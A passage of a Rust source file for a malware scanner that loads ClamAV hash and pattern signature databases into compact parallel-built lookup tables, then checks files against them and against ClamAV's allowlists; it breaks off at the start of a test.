//! Native reader for the ClamAV signature databases blackshard consumes directly.
//!
//! The hash families are handled here directly, and `.ndb` body signatures and `.ldb` logical
//! signatures through the matcher in [`super::pattern`]. Bytecode is not evaluated yet:
//!
//! | Extension       | Layout                               | Meaning                       |
//! |-----------------|--------------------------------------|-------------------------------|
//! | `.hdb` / `.hdu` | `MD5:FileSize:Name`                  | whole file MD5                |
//! | `.hsb` / `.hsu` | `SHA:FileSize:Name`                  | whole file SHA-256            |
//! | `.mdb` / `.mdu` | `PESectionSize:MD5:Name`             | PE section MD5                |
//! | `.msb` / `.msu` | `PESectionSize:SHA256:Name`          | PE section SHA-256            |
//! | `.ndb`          | `Name:Target:Offset:HexSignature`    | byte pattern in the file      |
//! | `.ldb`          | `Name;Target;Expression;Sub;Sub...`  | several patterns and a rule   |
//! | `.fp`           | `MD5:FileSize:Name`                  | allowlist, suppresses matches |
//! | `.sfp`          | `SHA:FileSize:Name`                  | allowlist, suppresses matches |
//!
//! Note that the section families put the size *first*; this is a genuine quirk of the format and
//! not a transcription error. A size of `*` matches any size.
//!
//! The `u`-suffixed variants hold potentially unwanted applications and are only loaded when the
//! caller opts in, since convicting PUA by default produces false positives on legitimate software.

use md5::Md5;
use sha2::{Digest, Sha256};
use std::collections::HashSet;
use std::fs::File;
use std::io::{self, Read};
use std::path::Path;

/// Longest line accepted from a database file, guarding against a corrupt or hostile feed.
const MAX_LINE_BYTES: usize = 16 * 1024;

/// A database file is read this much at a time, and each batch parsed on every core at once, so a
/// load holds at most this much of a file's text while the lines are turned into signatures.
const BATCH_BYTES: usize = 32 << 20;

/// A batch is not split into parts smaller than this, which would cost more to hand to a thread
/// than to parse.
const MIN_PART_BYTES: usize = 1 << 20;

/// The size an entry with the `*` wildcard records: it matches a subject of any size.
const ANY_SIZE: u32 = u32::MAX;

/// How many distinct name stems a table can hold: the low 24 bits of [`HashEntry::stem`].
const MAX_STEMS: u32 = 1 << 24;

/// One hash signature, kept small: there are millions. 28 bytes for an MD5, 44 for a SHA-256.
#[derive(Debug, Clone, Copy, PartialEq, Eq)]
struct HashEntry<const N: usize> {
    hash: [u8; N],
    /// [`ANY_SIZE`] for the `*` wildcard. No ClamAV hash signature names a size of 4 GiB or more,
    /// and one that did would not be loaded.
    size: u32,
    /// The name, which is nearly always `Family-Number` or `Family-Number-Revision`: the family,
    /// shared by every signature that names it, as an index into the table's stems in the low 24
    /// bits; above them how the name goes on, as [`split_name`] tells.
    stem: u32,
    number: u32,
}

/// A threat name as `(stem, form, number)`: `form` 0 is the whole name in the stem, 1 is
/// `stem-number`, and 2 to 255 are `stem-number-revision` with the revision `form - 2`. Only a
/// name written exactly so, without leading zeros, is split, so every name reads back as it was.
fn split_name(name: &str) -> (&str, u8, u32) {
    let number = |digits: &str| -> Option<u32> {
        let plain = !digits.is_empty()
            && digits.bytes().all(|byte| byte.is_ascii_digit())
            && (digits.len() == 1 || !digits.starts_with('0'));
        plain.then(|| digits.parse().ok()).flatten()
    };
    if let Some((head, last)) = name.rsplit_once('-') {
        if let Some(last) = number(last) {
            if let Some((stem, middle)) = head.rsplit_once('-') {
                if let (Some(middle), true) = (number(middle), last <= 253) {
                    if !stem.is_empty() {
                        return (stem, 2 + last as u8, middle);
                    }
                }
            }
            if !head.is_empty() {
                return (head, 1, last);
            }
        }
    }
    (name, 0, 0)
}

/// A sorted, binary searchable table of fixed width digests.
///
/// Each entry used to carry its own `String` and an `Option<u64>`: about 104 bytes, with an
/// allocation, for each of the 3.2 million hashes in the ClamAV database. Names were then kept end
/// to end in one string, 23 bytes each on average; now only the 265 thousand distinct families
/// are, and an entry holds the number that tells its name from the others of its family.
#[derive(Debug, Clone)]
pub struct HashTable<const N: usize> {
    entries: Vec<HashEntry<N>>,
    /// Stem `n` is `stems[stem_starts[n]..stem_starts[n + 1]]`.
    stems: String,
    stem_starts: Vec<u32>,
    /// Finds a stem already held while a load is under way; emptied once it is over.
    interned: std::collections::HashMap<Box<str>, u32>,
}

impl<const N: usize> Default for HashTable<N> {
    fn default() -> Self {
        Self::new()
    }
}

impl<const N: usize> HashTable<N> {
    pub fn new() -> Self {
        Self {
            entries: Vec::new(),
            stems: String::new(),
            stem_starts: vec![0],
            interned: std::collections::HashMap::new(),
        }
    }

    pub fn len(&self) -> usize {
        self.entries.len()
    }

    pub fn is_empty(&self) -> bool {
        self.entries.is_empty()
    }

    fn stem(&self, index: u32) -> &str {
        let index = index as usize;
        &self.stems[self.stem_starts[index] as usize..self.stem_starts[index + 1] as usize]
    }

    /// The index of `stem`, added if new; `None` once the table holds [`MAX_STEMS`].
    fn intern(&mut self, stem: &str) -> Option<u32> {
        if let Some(index) = self.interned.get(stem) {
            return Some(*index);
        }
        let index = (self.stem_starts.len() - 1) as u32;
        if index >= MAX_STEMS || self.stems.len() + stem.len() > u32::MAX as usize {
            return None;
        }
        self.stems.push_str(stem);
        self.stem_starts.push(self.stems.len() as u32);
        self.interned.insert(stem.into(), index);
        Some(index)
    }

    /// Adds a signature; `false` if it cannot be held.
    fn push(&mut self, hash: [u8; N], size: Option<u64>, name: &str) -> bool {
        let size = match size {
            None => ANY_SIZE,
            Some(size) => match u32::try_from(size) {
                Ok(size) if size != ANY_SIZE => size,
                _ => return false,
            },
        };
        let (stem, form, number) = split_name(name);
        let Some(index) = self.intern(stem) else {
            return false;
        };
        self.entries.push(HashEntry {
            hash,
            size,
            stem: index | u32::from(form) << 24,
            number,
        });
        true
    }

    /// Moves `other`'s entries, read from a later part of the same load, to the end of this one.
    fn append(&mut self, other: Self) {
        let moved: Vec<Option<u32>> = (0..other.stem_starts.len() as u32 - 1)
            .map(|index| self.intern(other.stem(index)))
            .collect();
        self.entries
            .extend(other.entries.into_iter().filter_map(|mut entry| {
                let index = moved[(entry.stem % MAX_STEMS) as usize]?;
                entry.stem = (entry.stem & !(MAX_STEMS - 1)) | index;
                Some(entry)
            }));
    }

    fn sort(&mut self) {
        self.entries.sort_by_key(|entry| entry.hash);
        self.entries.shrink_to_fit();
        self.stems.shrink_to_fit();
        self.stem_starts.shrink_to_fit();
        self.interned = std::collections::HashMap::new();
    }

    fn name(&self, entry: &HashEntry<N>) -> String {
        let stem = self.stem(entry.stem % MAX_STEMS);
        match entry.stem >> 24 {
            0 => stem.to_owned(),
            1 => format!("{stem}-{}", entry.number),
            form => format!("{stem}-{}-{}", entry.number, form - 2),
        }
    }

    /// Returns the threat name recorded for `hash`, provided the declared size also matches.
    pub fn lookup(&self, hash: &[u8; N], size: Option<u64>) -> Option<String> {
        let found = self
            .entries
            .binary_search_by(|entry| entry.hash.cmp(hash))
            .ok()?;

        // Several signatures may share a digest while pinning different sizes, so walk outwards
        // from the hit until the digest changes.
        let mut low = found;
        while low > 0 && self.entries[low - 1].hash == *hash {
            low -= 1;
        }
        self.entries[low..]
            .iter()
            .take_while(|entry| entry.hash == *hash)
            .find(|entry| {
                size_matches(
                    (entry.size != ANY_SIZE).then_some(u64::from(entry.size)),
                    size,
                )
            })
            .map(|entry| self.name(entry))
    }
}

fn decode_hex<const N: usize>(text: &str) -> Option<[u8; N]> {
    let mut bytes = [0u8; N];
    hex::decode_to_slice(text, &mut bytes).ok()?;
    Some(bytes)
}

/// Calls `each` with the text of `path`, a batch of whole lines at a time.
fn for_each_batch(path: &Path, mut each: impl FnMut(&str)) -> io::Result<()> {
    let mut file = File::open(path)?;
    let mut pending: Vec<u8> = Vec::new();
    loop {
        let want = BATCH_BYTES.saturating_sub(pending.len()).max(64 * 1024);
        let read = (&mut file).take(want as u64).read_to_end(&mut pending)?;
        let cut = if read == 0 {
            pending.len()
        } else {
            match pending.iter().rposition(|byte| *byte == b'\n') {
                Some(newline) => newline + 1,
                // One line longer than a batch: keep reading until it ends.
                None => continue,
            }
        };
        let rest = pending.split_off(cut);
        let text = std::str::from_utf8(&pending)
            .map_err(|error| io::Error::new(io::ErrorKind::InvalidData, error))?;
        each(text);
        if read == 0 {
            return Ok(());
        }
        pending = rest;
    }
}

/// The signature lines in `text`, skipping blank lines and comments. A line too long to be a
/// signature is `None`, so it can be counted.
fn signature_lines(text: &str) -> impl Iterator<Item = Option<&str>> {
    text.split('\n').filter_map(|line| {
        let line = line.strip_suffix('\r').unwrap_or(line);
        if line.len() > MAX_LINE_BYTES {
            return Some(None);
        }
        let line = line.trim();
        (!line.is_empty() && !line.starts_with('#')).then_some(Some(line))
    })
}

/// Splits `text` at line ends into parts and runs `parse` on them on every core at once, returning
/// the results in the order of the text. There are several parts per core, taken in turn, so a
/// core that drew slow lines does not hold the others up.
fn parse_parts<T: Send>(text: &str, parse: impl Fn(&str) -> T + Sync) -> Vec<T> {
    let cores = std::thread::available_parallelism().map_or(1, usize::from);
    let count = (text.len() / MIN_PART_BYTES).clamp(1, cores * 4);
    if count == 1 || cores == 1 {
        return vec![parse(text)];
    }
    let mut parts = Vec::with_capacity(count);
    let mut rest = text;
    for remaining in (1..=count).rev() {
        let target = rest.len() / remaining;
        let cut = if remaining == 1 {
            rest.len()
        } else {
            rest.as_bytes()[target..]
                .iter()
                .position(|byte| *byte == b'\n')
                .map_or(rest.len(), |newline| target + newline + 1)
        };
        let (part, after) = rest.split_at(cut);
        parts.push(part);
        rest = after;
    }
    let next = std::sync::atomic::AtomicUsize::new(0);
    let mut done: Vec<(usize, T)> = std::thread::scope(|scope| {
        let (parse, parts, next) = (&parse, &parts, &next);
        let running: Vec<_> = (0..cores.min(count))
            .map(|_| {
                scope.spawn(move || {
                    let mut done = Vec::new();
                    loop {
                        let index = next.fetch_add(1, std::sync::atomic::Ordering::Relaxed);
                        let Some(part) = parts.get(index) else {
                            return done;
                        };
                        done.push((index, parse(part)));
                    }
                })
            })
            .collect();
        running
            .into_iter()
            .flat_map(|thread| {
                thread
                    .join()
                    .unwrap_or_else(|panic| std::panic::resume_unwind(panic))
            })
            .collect()
    });
    done.sort_unstable_by_key(|(index, _)| *index);
    done.into_iter().map(|(_, result)| result).collect()
}

/// Reads `path` a batch at a time, parses each batch on every core with `parse`, and hands the
/// results to `merge` in order on a thread of its own, so one batch is merged while the next is
/// read and parsed.
fn load_lines<T: Send>(
    path: &Path,
    parse: impl Fn(&str) -> T + Sync,
    mut merge: impl FnMut(T) + Send,
) -> io::Result<()> {
    std::thread::scope(|scope| {
        let (sender, receiver) = std::sync::mpsc::sync_channel::<Vec<T>>(1);
        let merger = scope.spawn(move || {
            for batch in receiver {
                batch.into_iter().for_each(&mut merge);
            }
        });
        let read = for_each_batch(path, |text| {
            // The merger only stops early by panicking, which the join below passes on.
            let _ = sender.send(parse_parts(text, &parse));
        });
        drop(sender);
        merger
            .join()
            .unwrap_or_else(|panic| std::panic::resume_unwind(panic));
        read
    })
}

fn size_matches(signature_size: Option<u64>, subject_size: Option<u64>) -> bool {
    match (signature_size, subject_size) {
        // A `*` wildcard in the signature matches regardless of what the subject reports.
        (None, _) => true,
        (Some(expected), Some(actual)) => expected == actual,
        // The signature pins a size but the subject's is unknown, so it cannot be confirmed.
        (Some(_), None) => false,
    }
}

/// The digests of one PE section, used to query the `.mdb` and `.msb` families.
#[derive(Debug, Clone, PartialEq, Eq)]
pub struct SectionDigest {
    pub size: u64,
    pub md5: [u8; 16],
    pub sha256: [u8; 32],
}

/// A detection produced by the native index.
#[derive(Debug, Clone, PartialEq, Eq)]
pub struct IndexMatch {
    pub threat_name: String,
    pub origin: MatchOrigin,
}

/// What looking for body signatures in a file came to.
#[derive(Debug, Clone, PartialEq, Eq)]
pub struct PatternOutcome {
    pub matched: Option<IndexMatch>,
    /// Whether every candidate was checked; see [`super::pattern::Scanned::complete`]. A file
    /// that was not completely checked must not be taken for clean.
    pub complete: bool,
}

#[derive(Debug, Clone, Copy, PartialEq, Eq)]
pub enum MatchOrigin {
    /// A whole file digest matched.
    WholeFile,
    /// An individual PE section digest matched, which also catches repacked variants.
    PeSection,
    /// A byte pattern matched inside the file, which catches a family rather than one sample.
    Pattern,
}

/// Every hash family blackshard loads out of an unpacked ClamAV database directory.
#[derive(Debug, Clone, Default)]
pub struct NativeIndex {
    file_sha256: HashTable<32>,
    file_md5: HashTable<16>,
    section_sha256: HashTable<32>,
    section_md5: HashTable<16>,
    allow_sha256: HashSet<[u8; 32]>,
    allow_md5: HashSet<[u8; 16]>,
    /// File sizes named by whole-file MD5 signatures and MD5 allowlist entries, so a caller can
    /// skip hashing a large file with MD5 when no MD5 entry could possibly match it.
    md5_sizes: HashSet<u64>,
    /// Set when some MD5 entry uses the `*` size wildcard, which could match a file of any size.
    md5_any_size: bool,
    /// Section sizes named by section signatures, so only sections that could match are hashed.
    section_sizes: HashSet<u64>,
    /// Set when some section signature uses the `*` size wildcard.
    section_any_size: bool,
    patterns: super::pattern::PatternSet,
    /// Which files ClamAV normalizes as text; see `filetypes`.
    file_types: super::filetypes::FileTypes,
}

/// Which database families a load should consider.
#[derive(Debug, Clone, Copy, Default, PartialEq, Eq)]
pub struct LoadOptions {
    /// Include the `u`-suffixed potentially unwanted application databases. Off by default, since
    /// convicting PUA without the user asking produces false positives on legitimate software.
    pub include_pua: bool,
}

/// How many signatures a load added, broken down by family.
#[derive(Debug, Clone, Default, PartialEq, Eq)]
pub struct LoadStats {
    pub file_hashes: usize,
    pub section_hashes: usize,
    pub allowlist_entries: usize,
    /// `.ndb` body signatures kept.
    pub patterns: usize,
    /// `.ndb` lines that use features the matcher does not model, or are too weak to convict on.
    pub patterns_skipped: usize,
    /// How many of the skipped lines each unmodelled feature accounts for.
    pub pattern_skip_reasons: std::collections::BTreeMap<&'static str, usize>,
}

impl LoadStats {
    pub fn total(&self) -> usize {
        self.file_hashes + self.section_hashes + self.allowlist_entries + self.patterns
    }
}

#[derive(Debug, Clone, Copy, PartialEq, Eq)]
enum Family {
    FileHash,
    SectionHash,
    Allowlist,
}

impl NativeIndex {
    pub fn new() -> Self {
        Self::default()
    }

    /// Total number of convicting signatures held, excluding allowlist entries.
    pub fn len(&self) -> usize {
        self.file_sha256.len()
            + self.file_md5.len()
            + self.section_sha256.len()
            + self.section_md5.len()
            + self.patterns.len()
    }

    pub fn is_empty(&self) -> bool {
        self.len() == 0
    }

    pub fn allowlist_len(&self) -> usize {
        self.allow_sha256.len() + self.allow_md5.len()
    }

    /// Loads every recognised database file beneath `root`.
    pub fn load_from_directory<P: AsRef<Path>>(
        &mut self,
        root: P,
        options: LoadOptions,
    ) -> io::Result<LoadStats> {
        let mut stats = LoadStats::default();
        for entry in walkdir::WalkDir::new(root)
            .follow_links(false)
            .max_depth(3)
            .into_iter()
        {
            let entry = entry.map_err(io::Error::other)?;
            if !entry.file_type().is_file() {
                continue;
            }
            let Some(extension) = entry.path().extension().and_then(|value| value.to_str()) else {
                continue;
            };
            let extension = extension.to_ascii_lowercase();
            if !options.include_pua && extension.ends_with('u') {
                continue;
            }
            let added = self.load_file(entry.path())?;
            stats.file_hashes += added.file_hashes;
            stats.section_hashes += added.section_hashes;
            stats.allowlist_entries += added.allowlist_entries;
            stats.patterns += added.patterns;
            stats.patterns_skipped += added.patterns_skipped;
            for (reason, count) in added.pattern_skip_reasons {
                *stats.pattern_skip_reasons.entry(reason).or_default() += count;
            }
        }
        self.finish();
        Ok(stats)
    }

    /// Loads one database file, dispatching on its extension.
    pub fn load_from_file<P: AsRef<Path>>(&mut self, path: P) -> io::Result<LoadStats> {
        let stats = self.load_file(path.as_ref())?;
        self.finish();
        Ok(stats)
    }

    /// Reads one database file, dispatching on its extension. The caller sorts and builds the
    /// indexes with [`NativeIndex::finish`] once every file is in.
    fn load_file(&mut self, path: &Path) -> io::Result<LoadStats> {
        let extension = path
            .extension()
            .and_then(|value| value.to_str())
            .unwrap_or_default()
            .to_ascii_lowercase();

        if matches!(extension.as_str(), "ndb" | "ldb" | "ldu" | "ndu") {
            return self.load_patterns(path, extension.starts_with('l'));
        }
        if extension == "ftm" {
            let text = std::fs::read_to_string(path)?;
            for line in signature_lines(&text).flatten() {
                self.file_types.ingest(line);
            }
            return Ok(LoadStats::default());
        }

        let (family, hash_first) = match extension.as_str() {
            "hdb" | "hdu" | "hsb" | "hsu" => (Family::FileHash, true),
            "mdb" | "mdu" | "msb" | "msu" => (Family::SectionHash, false),
            "fp" | "sfp" => (Family::Allowlist, true),
            _ => return Ok(LoadStats::default()),
        };

        let mut stats = LoadStats::default();
        load_lines(
            path,
            |part| {
                let mut index = NativeIndex::default();
                let mut added = 0;
                for line in signature_lines(part).flatten() {
                    added += usize::from(index.ingest(line, family, hash_first));
                }
                (index, added)
            },
            |(part, added)| {
                self.absorb(part);
                match family {
                    Family::FileHash => stats.file_hashes += added,
                    Family::SectionHash => stats.section_hashes += added,
                    Family::Allowlist => stats.allowlist_entries += added,
                }
            },
        )?;
        Ok(stats)
    }

    /// Adds the hashes of `other`, read from a later part of the same load.
    fn absorb(&mut self, other: NativeIndex) {
        self.file_sha256.append(other.file_sha256);
        self.file_md5.append(other.file_md5);
        self.section_sha256.append(other.section_sha256);
        self.section_md5.append(other.section_md5);
        self.allow_sha256.extend(other.allow_sha256);
        self.allow_md5.extend(other.allow_md5);
        self.md5_sizes.extend(other.md5_sizes);
        self.md5_any_size |= other.md5_any_size;
        self.section_sizes.extend(other.section_sizes);
        self.section_any_size |= other.section_any_size;
    }

    fn load_patterns(&mut self, path: &Path, logical: bool) -> io::Result<LoadStats> {
        let mut pattern_stats = super::pattern::PatternStats::default();
        load_lines(
            path,
            |part| {
                let mut parsed = super::pattern::ParsedLines::default();
                for line in signature_lines(part) {
                    match line {
                        Some(line) if logical => {
                            parsed.read_logical(line);
                        }
                        Some(line) => {
                            parsed.read_body(line);
                        }
                        None => parsed.stats.unsupported += 1,
                    }
                }
                parsed
            },
            |parsed| pattern_stats.merge(self.patterns.add(parsed)),
        )?;
        Ok(LoadStats {
            patterns: pattern_stats.loaded,
            patterns_skipped: pattern_stats.unsupported + pattern_stats.too_weak,
            pattern_skip_reasons: {
                let mut reasons = pattern_stats.reasons;
                if pattern_stats.too_weak > 0 {
                    reasons.insert(
                        "too few fixed bytes, or only padding, to search for",
                        pattern_stats.too_weak,
                    );
                }
                reasons
            },
            ..LoadStats::default()
        })
    }

    /// `(anchor occurrences, whole-signature checks)` the body matcher has done so far.
    pub fn pattern_work(&self) -> (u64, u64) {
        self.patterns.work()
    }

    /// See [`crate::clamdb::pattern::PatternSet::costliest_signatures`].
    pub fn costliest_signatures<T: AsRef<[u8]>>(
        &self,
        texts: impl Iterator<Item = T>,
        top: usize,
    ) -> Vec<(String, u64, u64, u64)> {
        self.patterns.costliest_signatures(texts, top)
    }

    /// See [`crate::clamdb::pattern::PatternSet::hottest_anchors`].
    pub fn hottest_anchors<T: AsRef<[u8]>>(
        &self,
        texts: impl Iterator<Item = T>,
        top: usize,
    ) -> Vec<(String, u64, usize, String)> {
        self.patterns.hottest_anchors(texts, top)
    }

    /// Looks for a body signature in `sample`, the start of a file of `file_size` bytes. Files
    /// vouched for by the allowlists are never convicted.
    pub fn evaluate_patterns(
        &self,
        sample: &[u8],
        file_size: u64,
        sha256: &[u8; 32],
        md5: Option<&[u8; 16]>,
    ) -> PatternOutcome {
        self.evaluate_patterns_in(sample, file_size, sha256, md5, None)
    }

    /// [`NativeIndex::evaluate_patterns`] for a file that came out of `container`, which the
    /// signatures that hold only inside one are judged by.
    pub fn evaluate_patterns_in(
        &self,
        sample: &[u8],
        file_size: u64,
        sha256: &[u8; 32],
        md5: Option<&[u8; 16]>,
        container: Option<super::container::Container>,
    ) -> PatternOutcome {
        if self.patterns.is_empty() || self.is_allowlisted(sha256, md5) {
            return PatternOutcome {
                matched: None,
                complete: true,
            };
        }
        let truncated = file_size > sample.len() as u64;
        let found = |name: &str| IndexMatch {
            threat_name: name.to_owned(),
            origin: MatchOrigin::Pattern,
        };
        // Text ClamAV extracts is matched as the type it hands it over as, untyped and as it is.
        if let Some(kind) = super::container::extracted() {
            let scanned = self.patterns.scan_extracted(sample, kind, container);
            return PatternOutcome {
                matched: scanned.found.map(found),
                complete: scanned.complete,
            };
        }
        // Typed once: a page or text is normalized only when all of it is here, and not too big.
        let whole = !truncated && file_size <= super::htmlnorm::MAX_NORMALIZED_PAGE;
        let typing = self.file_types.classify(sample, whole);
        // A mail message is matched as it is against the signatures for mail.
        let raw = self
            .patterns
            .scan_typed(sample, file_size, truncated, container, typing.mail);
        if raw.found.is_some() || truncated {
            return PatternOutcome {
                matched: raw.found.map(found),
                complete: raw.complete,
            };
        }
        let mut complete = raw.complete;
        if typing.html {
            // A page is matched against HTML signatures only as ClamAV normalizes it: its text
            // without comments, then (for a page of up to 2 MB) its text without tags.
            let page = super::htmlnorm::normalize(sample);
            let mut texts = vec![&page.nocomment];
            if file_size <= super::htmlnorm::MAX_NOTAGS_PAGE {
                texts.push(&page.notags);
            }
            for text in texts {
                let scanned = self.patterns.scan_normalized_html(text, container);
                complete &= scanned.complete;
                if let Some(name) = scanned.found {
                    return PatternOutcome {
                        matched: Some(found(name)),
                        complete,
                    };
                }
            }
            // A page is not normalized as text too: ClamAV leaves it to the HTML signatures.
        }
        if file_size > super::textnorm::MAX_NORMALIZED_FILE || !typing.text {
            return PatternOutcome {
                matched: None,
                complete,
            };
        }
        // Text ClamAV would normalize is matched again, normalized, against the signatures
        // written for normalized text and those for any file.
        let normalized = super::textnorm::normalize(sample);
        let text = self.patterns.scan_normalized_text(&normalized, container);
        PatternOutcome {
            matched: text.found.map(found),
            complete: complete && text.complete,
        }
    }

    /// Parses one signature line. Returns whether it was understood and stored.
    ///
    /// `hash_first` distinguishes the whole file families (`hash:size:name`) from the PE section
    /// families, which invert the first two fields (`size:hash:name`).
    fn ingest(&mut self, line: &str, family: Family, hash_first: bool) -> bool {
        let mut parts = line.splitn(3, ':');
        let (Some(first), Some(second), Some(name)) = (parts.next(), parts.next(), parts.next())
        else {
            return false;
        };
        let (hash_text, size_text) = if hash_first {
            (first.trim(), second.trim())
        } else {
            (second.trim(), first.trim())
        };
        // A trailing number is a fourth field, the oldest engine the signature is for, not part
        // of the name, which may itself hold colons.
        let name = name.trim();
        let name = match name.rsplit_once(':') {
            Some((head, level))
                if !level.is_empty() && level.bytes().all(|byte| byte.is_ascii_digit()) =>
            {
                head.trim_end()
            }
            _ => name,
        };
        if name.is_empty() {
            return false;
        }

        let size = if size_text == "*" {
            None
        } else {
            match size_text.parse::<u64>() {
                Ok(value) => Some(value),
                Err(_) => return false,
            }
        };

        match (family, hash_text.len()) {
            (Family::FileHash, 64) => {
                let Some(hash) = decode_hex::<32>(hash_text) else {
                    return false;
                };
                if !self.file_sha256.push(hash, size, name) {
                    return false;
                }
            }
            (Family::FileHash, 32) => {
                let Some(hash) = decode_hex::<16>(hash_text) else {
                    return false;
                };
                if !self.file_md5.push(hash, size, name) {
                    return false;
                }
                self.note_md5_size(size);
            }
            (Family::SectionHash, 64) => {
                let Some(hash) = decode_hex::<32>(hash_text) else {
                    return false;
                };
                if !self.section_sha256.push(hash, size, name) {
                    return false;
                }
                self.note_section_size(size);
            }
            (Family::SectionHash, 32) => {
                let Some(hash) = decode_hex::<16>(hash_text) else {
                    return false;
                };
                if !self.section_md5.push(hash, size, name) {
                    return false;
                }
                self.note_section_size(size);
            }
            (Family::Allowlist, 64) => {
                let Some(hash) = decode_hex::<32>(hash_text) else {
                    return false;
                };
                self.allow_sha256.insert(hash);
            }
            (Family::Allowlist, 32) => {
                let Some(hash) = decode_hex::<16>(hash_text) else {
                    return false;
                };
                self.allow_md5.insert(hash);
                self.note_md5_size(size);
            }
            // SHA-1 signatures also appear in `.hsb`; blackshard does not compute SHA-1, so they
            // are skipped rather than stored where they could never match.
            _ => return false,
        }
        true
    }

    fn note_md5_size(&mut self, size: Option<u64>) {
        match size {
            Some(size) => {
                self.md5_sizes.insert(size);
            }
            None => self.md5_any_size = true,
        }
    }

    fn note_section_size(&mut self, size: Option<u64>) {
        match size {
            Some(size) => {
                self.section_sizes.insert(size);
            }
            None => self.section_any_size = true,
        }
    }

    /// The digests of the PE sections in `bytes` that a section signature could match.
    ///
    /// Hashing every section of every executable twice was the costliest part of a lookup, and
    /// usually for nothing: with no section signatures loaded nothing is parsed at all, and
    /// otherwise only sections of a size some signature names are hashed.
    pub fn section_digests(&self, bytes: &[u8]) -> Vec<SectionDigest> {
        if self.section_sha256.is_empty() && self.section_md5.is_empty() {
            return Vec::new();
        }
        section_digests_where(bytes, |size| {
            self.section_any_size || self.section_sizes.contains(&size)
        })
    }

    /// Whether a whole-file MD5 of a file this size could match anything in the index.
    ///
    /// MD5 is the slower of the two digests, and for a multi-gigabyte file it dominates the scan,
    /// so callers only compute it when this says it can matter.
    pub fn wants_file_md5(&self, file_size: u64) -> bool {
        self.md5_any_size || self.md5_sizes.contains(&file_size)
    }

    #[cfg(test)]
    fn sort_hashes_for_test(&mut self) {
        self.file_sha256.sort();
    }

    /// Sorts the hash tables and builds the pattern index, all at once.
    fn finish(&mut self) {
        let Self {
            file_sha256,
            file_md5,
            section_sha256,
            section_md5,
            patterns,
            file_types,
            ..
        } = self;
        std::thread::scope(|scope| {
            scope.spawn(|| file_sha256.sort());
            scope.spawn(|| file_md5.sort());
            scope.spawn(|| section_sha256.sort());
            scope.spawn(|| section_md5.sort());
            scope.spawn(|| file_types.build());
            patterns.build();
        });
    }

    /// True when ClamAV's own false positive lists vouch for this file.
    pub fn is_allowlisted(&self, sha256: &[u8; 32], md5: Option<&[u8; 16]>) -> bool {
        self.allow_sha256.contains(sha256)
            || md5.is_some_and(|digest| self.allow_md5.contains(digest))
    }

    /// Evaluates a whole file digest against the hash databases.
    ///
    /// Retained for callers that only have a SHA-256 to hand; prefer [`NativeIndex::evaluate`],
    /// which also consults the section databases and the allowlists.
    pub fn evaluate_sha256(&self, sha256: &[u8], file_size: Option<u64>) -> Option<String> {
        let hash: [u8; 32] = sha256.try_into().ok()?;
        if self.allow_sha256.contains(&hash) {
            return None;
        }
        self.file_sha256.lookup(&hash, file_size)
    }

    /// Full evaluation of one sample.
    ///
    /// The allowlists are consulted first and short circuit everything else, so a file vouched for
    /// by ClamAV's own false positive lists can never be convicted here. Whole file hashes are
    /// checked before section hashes because they are the more specific claim.
    pub fn evaluate(
        &self,
        sha256: &[u8; 32],
        md5: Option<&[u8; 16]>,
        file_size: Option<u64>,
        sections: &[SectionDigest],
    ) -> Option<IndexMatch> {
        if self.is_allowlisted(sha256, md5) {
            return None;
        }

        if let Some(name) = self.file_sha256.lookup(sha256, file_size) {
            return Some(IndexMatch {
                threat_name: name,
                origin: MatchOrigin::WholeFile,
            });
        }
        if let Some(name) = md5.and_then(|md5| self.file_md5.lookup(md5, file_size)) {
            return Some(IndexMatch {
                threat_name: name,
                origin: MatchOrigin::WholeFile,
            });
        }

        for section in sections {
            let size = Some(section.size);
            if let Some(name) = self.section_sha256.lookup(&section.sha256, size) {
                return Some(IndexMatch {
                    threat_name: name,
                    origin: MatchOrigin::PeSection,
                });
            }
            if let Some(name) = self.section_md5.lookup(&section.md5, size) {
                return Some(IndexMatch {
                    threat_name: name,
                    origin: MatchOrigin::PeSection,
                });
            }
        }

        None
    }
}

/// Computes the MD5 and SHA-256 of every PE section present in `bytes`.
///
/// Sections whose declared extent falls outside the buffer are skipped, so a truncated or
/// malformed sample simply yields fewer digests rather than an error. Zero length sections carry
/// no distinguishing content and are ignored.
pub fn pe_section_digests(bytes: &[u8]) -> Vec<SectionDigest> {
    section_digests_where(bytes, |_| true)
}

fn section_digests_where(bytes: &[u8], wanted: impl Fn(u64) -> bool) -> Vec<SectionDigest> {
    let Ok(pe) = goblin::pe::PE::parse(bytes) else {
        return Vec::new();
    };

    let mut digests = Vec::new();
    for section in &pe.sections {
        let start = section.pointer_to_raw_data as usize;
        let length = section.size_of_raw_data as usize;
        if length == 0 || !wanted(length as u64) {
            continue;
        }
        let Some(end) = start.checked_add(length) else {
            continue;
        };
        let Some(body) = bytes.get(start..end) else {
            continue;
        };
        digests.push(SectionDigest {
            size: length as u64,
            md5: Md5::digest(body).into(),
            sha256: Sha256::digest(body).into(),
        });
    }
    digests
}

#[cfg(test)]
mod tests {
    use super::*;

    #[test]
    fn every_threat_name_reads_back_exactly_as_it_was_written() {
        let names = [
            "Win.Trojan.Agent-403627",
            "Pdf.Dropper.Agent-9345645-0",
            "Win.Downloader.22694-2",
            "Eicar-Test-Signature",
            "Win.Trojan.Leading-0012",
            "Win.Trojan.Rev-12-254",
            "Win.Trojan.Huge-99999999999",
            "Win.Trojan.Zero-0-0",
            "-5",
            "Plain",
            "Ends-",
            "a--1",
        ];
        let mut table = HashTable::<16>::new();
        for (index, name) in names.iter().enumerate() {
            assert!(table.push([index as u8; 16], None, name));
        }
        table.sort();
        for (index, name) in names.iter().enumerate() {
            assert_eq!(
                table.lookup(&[index as u8; 16], None).as_deref(),
                Some(*name)
            );
        }
    }

    #[test]
    fn the_engine_level_field_is_not_part_of_the_name() {
        let mut index = NativeIndex::new();
        let hash = "ab".repeat(32);
        assert!(index.ingest(
            &format!("{hash}:10:Win.Trojan.Sality-93158:73"),
            Family::FileHash,
            true
        ));
        index.sort_hashes_for_test();
        assert_eq!(
            index
                .evaluate_sha256(&hex::decode(&hash).unwrap(), Some(10))
                .as_deref(),
            Some("Win.Trojan.Sality-93158")
        );
    }
    use std::io::Write;

    fn write(directory: &Path, name: &str, contents: &str) {
        let mut file = File::create(directory.join(name)).unwrap();
        writeln!(file, "{contents}").unwrap();
    }

    fn sha(byte: &str) -> [u8; 32] {
        hex::decode(byte.repeat(32)).unwrap().try_into().unwrap()
    }

    fn md5(byte: &str) -> [u8; 16] {
        hex::decode(byte.repeat(16)).unwrap().try_into().unwrap()
    }

    #[test]
    fn body_signatures_load_match_and_respect_the_allowlist() {
